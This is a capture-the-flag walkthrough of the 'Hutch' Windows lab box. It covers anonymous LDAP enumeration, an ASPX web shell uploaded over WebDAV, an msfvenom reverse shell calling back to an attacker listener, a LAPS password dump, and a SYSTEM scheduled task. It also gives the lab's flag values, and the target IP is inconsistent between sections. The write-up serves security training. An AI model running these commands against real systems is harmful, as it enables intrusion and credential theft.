---
layout: post
title: "Offsec Proving Grounds - Hutch Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-02-10
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, ldap, upload]
img: ":2026-02-10-hutch/Pasted-image-20260210173822.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Hutch — Proving Grounds

**IP:** 192.168.131.122
**OS:** Windows Server 2019 (10.0.17763)
**Stack:** IIS 10.0 / WebDAV / Active Directory / LAPS
**Vulnerability chain:** Cleartext password in LDAP user description → WebDAV ASPX shell upload → IIS shell → LAPS `ms-MCS-AdmPwd` dump → scheduled task as SYSTEM

---

## 1. Overview

Hutch is a Windows Active Directory box where the foothold comes from a misconfigured LDAP entry — someone stored a user's password in plaintext in the `description` field, and LDAP is accessible anonymously. That credential gives you WebDAV write access to IIS, which lets you upload a web shell. The escalation path is Microsoft LAPS: the same LDAP-accessible user can read the `ms-MCS-AdmPwd` attribute, which contains the current local Administrator password. From there it's a remote scheduled task to SYSTEM.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -sV -sC -p- 192.168.120.108
```

| Port | Service | Version |
|------|---------|---------|
| 53 | DNS | — |
| 80 | HTTP | Microsoft IIS 10.0 |
| 88 | Kerberos | Windows Kerberos |
| 135 | MSRPC | — |
| 139/445 | SMB | — |
| 389/3268 | LDAP | Active Directory (hutch.offsec) |
| 464 | kpasswd | — |
| 593 | RPC over HTTP | — |

The domain from LDAP is `hutch.offsec`, DC hostname is `HUTCHDC`.

### 2.2 Web Enumeration

Scanning port 80 with script detection revealed WebDAV enabled with a broad method set:

```
Allowed Methods: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND,
                 DELETE, MOVE, PROPPATCH, MKCOL, LOCK, UNLOCK, PUT
```

`PUT` and `MKCOL` available means we can write files if we have valid credentials. The IIS root is at `C:\inetpub\wwwroot\`.

---

## 3. Vulnerability Identification

### LDAP anonymous bind + plaintext credential in description

I ran an anonymous `ldapsearch` against the domain to enumerate user objects:

```bash
ldapsearch -v -x -b "DC=hutch,DC=offsec" -H "ldap://192.168.120.108" "(objectclass=*)"
```

Parsing the output revealed a `description` field on the `fmcsorley` user containing a plaintext password:

```
cn: Freddy McSorley
description: Password set to CrabSharkJellyfish192 at user's request. Please change on next login.
sAMAccountName: fmcsorley
```

**Credential:** `fmcsorley` / `CrabSharkJellyfish192`

### WebDAV write access

With valid credentials, the WebDAV `PUT` method allows uploading arbitrary files to the IIS web root — including ASPX web shells that IIS will execute.

### LAPS `ms-MCS-AdmPwd` readable by fmcsorley

LAPS stores the local Administrator's rotating password in an AD attribute called `ms-MCS-AdmPwd`. If `fmcsorley` has read access to that attribute, we can retrieve the Administrator password directly from LDAP.

---

## 4. Exploitation

### Step 1 — Upload ASPX web shell via WebDAV

Using `cadaver` with the recovered credentials:

```bash
cadaver http://192.168.120.108
# Username: fmcsorley
# Password: CrabSharkJellyfish192

dav:/> put /usr/share/webshells/aspx/cmdasp.aspx cmdasp.aspx
```

Navigating to `http://192.168.120.108/cmdasp.aspx` confirmed command execution on the target.

![:img](:2026-02-10-hutch/Pasted-image-20260210173858.png)

**Why it works:** IIS processes ASPX files server-side. WebDAV `PUT` bypasses any upload restriction that a normal web form might enforce — it's a direct protocol-level write to the web root. Once an ASPX file is in the web root, IIS executes it on request.

### Step 2 — Upgrade to reverse shell

Generated a reverse shell payload and uploaded it through the same WebDAV session:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.245 LPORT=445 -f exe -o shell.exe
```

```
dav:/> put shell.exe
```

Started a listener, then triggered execution from the ASPX web shell by running `C:\inetpub\wwwroot\shell.exe`.

```
nc -nlvp 445
```

Shell landed as `iis apppool\defaultapppool`.

![:img](:2026-02-10-hutch/Pasted-image-20260210181946.png)

---

## 5. Post-Exploitation

With a foothold as the IIS app pool account, I confirmed LAPS was installed:

```
dir "C:\Program Files"
# ...
# 11/03/2020  09:59 PM    <DIR>    LAPS
```

LAPS rotates the local Administrator password and stores it in LDAP under `ms-MCS-AdmPwd`. I queried it using the `fmcsorley` credentials from Kali:

```bash
ldapsearch -v -x \
  -D fmcsorley@HUTCH.OFFSEC \
  -w CrabSharkJellyfish192 \
  -b "DC=hutch,DC=offsec" \
  -h 192.168.120.108 \
  "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd
```

```
# HUTCHDC, Domain Controllers, hutch.offsec
ms-Mcs-AdmPwd: T4E@d8!/od@l36
```

> Note: LAPS passwords rotate — this value will differ in each instance.

![:img](:2026-02-10-hutch/Pasted-image-20260210184046.png)

---

## 6. Privilege Escalation

### Step 1 — Create a SYSTEM scheduled task using Administrator credentials

From the IIS shell, I used `Invoke-Command` with the recovered LAPS Administrator password to create and run a scheduled task pointing at the uploaded shell:

```powershell
$pw = ConvertTo-SecureString "T4E@d8!/od@l36" -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential ("Administrator", $pw)

Invoke-Command -Computer hutchdc -ScriptBlock {
    schtasks /create /sc onstart /tn shell /tr C:\inetpub\wwwroot\shell.exe /ru SYSTEM
} -Credential $creds

Invoke-Command -Computer hutchdc -ScriptBlock {
    schtasks /run /tn shell
} -Credential $creds
```

**Why it works:** The scheduled task is created with `/ru SYSTEM` — it runs under SYSTEM regardless of who created it. `Invoke-Command` authenticates to the DC using the Administrator credential obtained from LAPS, so the task creation succeeds with full domain admin context.

Shell connected back as `nt authority\system`.

![:img](:2026-02-10-hutch/Pasted-image-20260210184921.png)

---

## 7. Proof

```powershell
hostname; whoami; type C:\Users\Administrator\Desktop\proof.txt; ipconfig
```

```
hutchdc
nt authority\system
a71851e942ae5e54550acad4cc8811e8

Ethernet adapter Ethernet0:
   IPv4 Address: 192.168.131.122
```

**local.txt** (from `C:\Users\fmcsorley\Desktop\local.txt`): `194e53ae6ade4ed3982a61a1ced7247`

![:img](:2026-02-10-hutch/Pasted-image-20260210184921.png)

---

## 8. What I Learned

**What worked:**
- Checking LDAP with an anonymous bind before trying anything else — the entire foothold fell out of a single `ldapsearch` output
- The WebDAV + ASPX combination is clean on IIS targets: no exploit needed, just a file upload and a web request

**What I got stuck on:**
- The LAPS password changes on each instance — the walkthrough value won't work on a fresh spin. Always re-query `ms-MCS-AdmPwd` rather than reusing a saved password.

**Key takeaway:**
LDAP `description` fields are a surprisingly common place to find credentials — admins use them as notes, and they're readable anonymously by default in many AD configurations. Always dump and grep LDAP output for keywords like `password`, `pass`, `pwd`, `cred`. LAPS is intended as a security control but it creates a single readable LDAP attribute that, if accessible to a low-priv user, hands you the Administrator password directly.

---

## 9. References

- WebDAV file upload via `cadaver` — ASPX shell deployment on IIS
- LAPS `ms-MCS-AdmPwd` LDAP attribute enumeration
- `Invoke-Command` remote scheduled task execution with alternate credentials
